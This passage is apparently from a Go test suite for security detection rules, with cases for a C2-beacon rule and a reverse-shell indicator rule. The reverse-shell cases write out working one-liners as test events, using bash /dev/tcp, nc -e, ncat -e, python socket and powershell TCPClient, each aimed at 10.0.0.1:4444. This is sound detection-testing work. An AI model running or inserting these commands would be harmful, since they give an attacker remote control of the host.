			}},
			ShouldMatch: false,
		},
		{
			Name:     "c2 beacon negative - non-standard port",
			RuleName: "C2 Beacon Pattern",
			Events: []map[string]any{{
				"event_type":                "network_connection",
				"connection_interval_stddev": 2.0,
				"connection_count":           100,
				"dst_port":                  "9999",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 50: Reverse Shell Indicator
		// =====================================================================
		{
			Name:           "reverse shell positive - bash -i",
			RuleName:       "Reverse Shell Indicator",
			Events:         []map[string]any{{"event_type": "process_create", "command": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "reverse shell positive - nc -e",
			RuleName:       "Reverse Shell Indicator",
			Events:         []map[string]any{{"event_type": "process_create", "command": "nc 10.0.0.1 4444 -e /bin/bash"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "reverse shell positive - python socket",
			RuleName:       "Reverse Shell Indicator",
			Events:         []map[string]any{{"event_type": "process_create", "command": "python -c 'import socket;s=socket.socket();s.connect((\"10.0.0.1\",4444))'"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "reverse shell positive - powershell TCPClient",
			RuleName:       "Reverse Shell Indicator",
			Events:         []map[string]any{{"event_type": "process_create", "command": "powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('10.0.0.1',4444)\""}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "reverse shell positive - ncat -e",
			RuleName:       "Reverse Shell Indicator",
			Events:         []map[string]any{{"event_type": "process_create", "command": "ncat 10.0.0.1 4444 -e /bin/sh"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "reverse shell positive - /dev/tcp",
			RuleName:       "Reverse Shell Indicator",
			Events:         []map[string]any{{"event_type": "process_create", "command": "exec 5<>/dev/tcp/10.0.0.1/4444"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "reverse shell negative - normal bash",
			RuleName:    "Reverse Shell Indicator",
			Events:      []map[string]any{{"event_type": "process_create", "command": "bash -c 'echo hello world'"}},
			ShouldMatch: false,
		},
	}

	for _, tc := range tests {
		t.Run(tc.Name, func(t *testing.T) {
			result := engine.RunTest(tc)
			if !result.Passed {
				t.Errorf("test %q for rule %q failed: got %d alerts, shouldMatch=%v, expectedAlerts=%d, error=%s",
					tc.Name, tc.RuleName, result.AlertsFound, tc.ShouldMatch, tc.ExpectedAlerts, result.Error)
			}
		})
	}
}
